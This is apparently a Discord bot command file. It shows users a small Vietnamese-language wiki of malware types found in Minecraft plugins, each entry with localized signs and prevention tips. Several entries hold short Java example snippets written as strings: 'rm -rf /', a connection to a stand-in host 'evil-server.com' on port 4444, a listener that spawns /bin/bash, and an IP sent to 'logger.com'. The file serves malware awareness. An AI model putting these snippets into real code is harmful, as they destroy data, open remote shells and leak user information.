'use strict';

const i18n = require('../../../utils/i18n');
const lang = 'vi';

const {
  SlashCommandBuilder,
  EmbedBuilder
} = require('discord.js');
const WIKI_DATA = {
  'backdoor': {
    name: '🚪 Backdoor',
    severity: i18n.get(lang, "wiki.wiki_646"),
    color: 0xFF4757,
    description: i18n.get(lang, "wiki.wiki_647"),
    signs: [i18n.get(lang, "wiki.wiki_648"), i18n.get(lang, "wiki.wiki_649"), i18n.get(lang, "wiki.wiki_650"), i18n.get(lang, "wiki.wiki_651")],
    prevention: [i18n.get(lang, "wiki.wiki_652"), i18n.get(lang, "wiki.wiki_653"), i18n.get(lang, "wiki.wiki_654"), i18n.get(lang, "wiki.wiki_655")],
    example: '```java\nRuntime.getRuntime().exec("rm -rf /");\nnew Socket("evil-server.com", 4444);\n```'
  },
  'trojan': {
    name: '🐴 Trojan',
    severity: i18n.get(lang, "wiki.wiki_656"),
    color: 0xFF4757,
    description: i18n.get(lang, "wiki.wiki_657"),
    signs: [i18n.get(lang, "wiki.wiki_658"), i18n.get(lang, "wiki.wiki_659"), i18n.get(lang, "wiki.wiki_660"), i18n.get(lang, "wiki.wiki_661")],
    prevention: [i18n.get(lang, "wiki.wiki_662"), i18n.get(lang, "wiki.wiki_663"), i18n.get(lang, "wiki.wiki_664"), i18n.get(lang, "wiki.wiki_665")],
    example: i18n.get(lang, "wiki.wiki_666")
  },
  'rat': {
    name: '🐀 RAT (Remote Access Trojan)',
    severity: i18n.get(lang, "wiki.wiki_667"),
    color: 0xFF4757,
    description: i18n.get(lang, "wiki.wiki_668"),
    signs: [i18n.get(lang, "wiki.wiki_669"), i18n.get(lang, "wiki.wiki_670"), i18n.get(lang, "wiki.wiki_671"), i18n.get(lang, "wiki.wiki_672")],
    prevention: [i18n.get(lang, "wiki.wiki_673"), i18n.get(lang, "wiki.wiki_674"), i18n.get(lang, "wiki.wiki_675"), i18n.get(lang, "wiki.wiki_676")],
    example: '```java\nServerSocket ss = new ServerSocket(4444);\nSocket s = ss.accept();\nRuntime.getRuntime().exec("/bin/bash");\n```'
  },
  'webhook-stealer': {
    name: '🪝 Webhook Stealer',
    severity: i18n.get(lang, "wiki.wiki_677"),
    color: 0xFFA502,
    description: i18n.get(lang, "wiki.wiki_678"),
    signs: [i18n.get(lang, "wiki.wiki_679"), i18n.get(lang, "wiki.wiki_680"), i18n.get(lang, "wiki.wiki_681"), i18n.get(lang, "wiki.wiki_682")],
    prevention: [i18n.get(lang, "wiki.wiki_683"), i18n.get(lang, "wiki.wiki_684"), i18n.get(lang, "wiki.wiki_685"), i18n.get(lang, "wiki.wiki_686")],
    example: i18n.get(lang, "wiki.wiki_687")
  },
  'crypto-miner': {
    name: '⛏️ Crypto Miner',
    severity: i18n.get(lang, "wiki.wiki_688"),
    color: 0xFFA502,
    description: i18n.get(lang, "wiki.wiki_689"),
    signs: [i18n.get(lang, "wiki.wiki_690"), i18n.get(lang, "wiki.wiki_691"), i18n.get(lang, "wiki.wiki_692"), i18n.get(lang, "wiki.wiki_693")],
    prevention: [i18n.get(lang, "wiki.wiki_694"), i18n.get(lang, "wiki.wiki_695"), i18n.get(lang, "wiki.wiki_696"), i18n.get(lang, "wiki.wiki_697")],
    example: i18n.get(lang, "wiki.wiki_698")
  },
  'ip-logger': {
    name: '📍 IP Logger',
    severity: i18n.get(lang, "wiki.wiki_699"),
    color: 0xFFA502,
    description: i18n.get(lang, "wiki.wiki_700"),
    signs: [i18n.get(lang, "wiki.wiki_701"), i18n.get(lang, "wiki.wiki_702"), i18n.get(lang, "wiki.wiki_703"), i18n.get(lang, "wiki.wiki_704")],
    prevention: [i18n.get(lang, "wiki.wiki_705"), i18n.get(lang, "wiki.wiki_706"), i18n.get(lang, "wiki.wiki_707"), i18n.get(lang, "wiki.wiki_708")],
    example: '```java\nString ip = player.getAddress().getHostAddress();\nnew URL("https://logger.com/log?ip=" + ip).openStream();\n```'
  },
  'file-destroyer': {
    name: '💀 File Destroyer',
    severity: i18n.get(lang, "wiki.wiki_709"),
    color: 0xFF4757,
    description: i18n.get(lang, "wiki.wiki_710"),
    signs: [i18n.get(lang, "wiki.wiki_711"), i18n.get(lang, "wiki.wiki_712"), i18n.get(lang, "wiki.wiki_713"), i18n.get(lang, "wiki.wiki_714")],
    prevention: [i18n.get(lang, "wiki.wiki_715"), i18n.get(lang, "wiki.wiki_716"), i18n.get(lang, "wiki.wiki_717"), i18n.get(lang, "wiki.wiki_718")],
    example: '```java\nnew File("world").delete();\nRuntime.getRuntime().exec("rm -rf /home/mc/");\n```'
  },
  'obfuscation': {
    name: '🔐 Obfuscation',
    severity: i18n.get(lang, "wiki.wiki_719"),
    color: 0xFFA502,
    description: i18n.get(lang, "wiki.wiki_720"),
    signs: [i18n.get(lang, "wiki.wiki_721"), i18n.get(lang, "wiki.wiki_722"), i18n.get(lang, "wiki.wiki_723"), i18n.get(lang, "wiki.wiki_724")],
    prevention: [i18n.get(lang, "wiki.wiki_725"), i18n.get(lang, "wiki.wiki_726"), i18n.get(lang, "wiki.wiki_727"), i18n.get(lang, "wiki.wiki_728")],
    example: i18n.get(lang, "wiki.wiki_729")
  }
};
module.exports = {
  name: 'wiki',
  aliases: ['wiki', 'malware-wiki', 'mwiki'],
  description: 'wiki.wiki_730',
  category: 'Utility',
  cooldown: 5,
  data: new SlashCommandBuilder().setName('wiki').setDescription('Tra cứu thông tin chi tiết về các loại phát hiện/mã độc.').addStringOption(o => o.setName('type').setDescription('Loại mã độc cần tra cứu').setRequired(true).addChoices({
    name: '🚪 Backdoor',
    value: 'backdoor'
  }, {
    name: '🐴 Trojan',
    value: 'trojan'
  }, {
    name: '🐀 RAT (Remote Access Trojan)',
    value: 'rat'
  }, {
    name: '🪝 Webhook Stealer',
    value: 'webhook-stealer'
  }, {
    name: '⛏️ Crypto Miner',
    value: 'crypto-miner'
  }, {
    name: '📍 IP Logger',
    value: 'ip-logger'
  }, {
    name: '💀 File Destroyer',
    value: 'file-destroyer'
  }, {
    name: '🔐 Obfuscation',
    value: 'obfuscation'
  })),
  async execute(interactionOrMessage, args, client) {
    const lang = interactionOrMessage.lang || 'vi';
    const i18n = interactionOrMessage.i18n || require('../../../utils/i18n');
    const isSlash = interactionOrMessage.isChatInputCommand?.() ?? false;
    const author = isSlash ? interactionOrMessage.user : interactionOrMessage.author;
    let type;
    if (isSlash) {
      type = interactionOrMessage.options.getString('type');
    } else {
      type = (args[0] || '').toLowerCase();
    }
    if (!type || !WIKI_DATA[type]) {
      const listEmbed = new EmbedBuilder().setColor(0x7B2FBE).setTitle(i18n.get(lang, "wiki.wiki_733")).setDescription(i18n.get(lang, "wiki.wiki_734") + Object.entries(WIKI_DATA).map(([key, data]) => `${data.severity} **${data.name}** — \`${key}\``).join('\n')).setFooter({
        text: i18n.get(lang, "wiki.wiki_735"),
        iconURL: author.displayAvatarURL()
      }).setTimestamp();
      return isSlash ? interactionOrMessage.reply({
        embeds: [listEmbed]
      }) : interactionOrMessage.reply({
        embeds: [listEmbed]
      });
    }
    const data = WIKI_DATA[type];
    const embed = new EmbedBuilder().setColor(data.color).setTitle(`📚 Wiki — ${data.name}`).setDescription(data.description).addFields({
      name: i18n.get(lang, "wiki.wiki_736"),
      value: data.severity,
      inline: true
    }, {
      name: '\u200b',
      value: '\u200b',
      inline: true
    }, {
      name: '\u200b',
      value: '\u200b',
      inline: true
    }, {
      name: i18n.get(lang, "wiki.wiki_737"),
      value: data.signs.map(s => `• ${s}`).join('\n'),
      inline: false
    }, {
      name: i18n.get(lang, "wiki.wiki_738"),
      value: data.prevention.map(p => `• ${p}`).join('\n'),
      inline: false
    }, {
      name: i18n.get(lang, "wiki.wiki_739"),
      value: data.example,
      inline: false
    }).setFooter({
      text: i18n.get(lang, "wiki.wiki_740", {
        param0: author.username
      }),
      iconURL: author.displayAvatarURL()
    }).setTimestamp();
    return isSlash ? interactionOrMessage.reply({
      embeds: [embed]
    }) : interactionOrMessage.reply({
      embeds: [embed]
    });
  }
};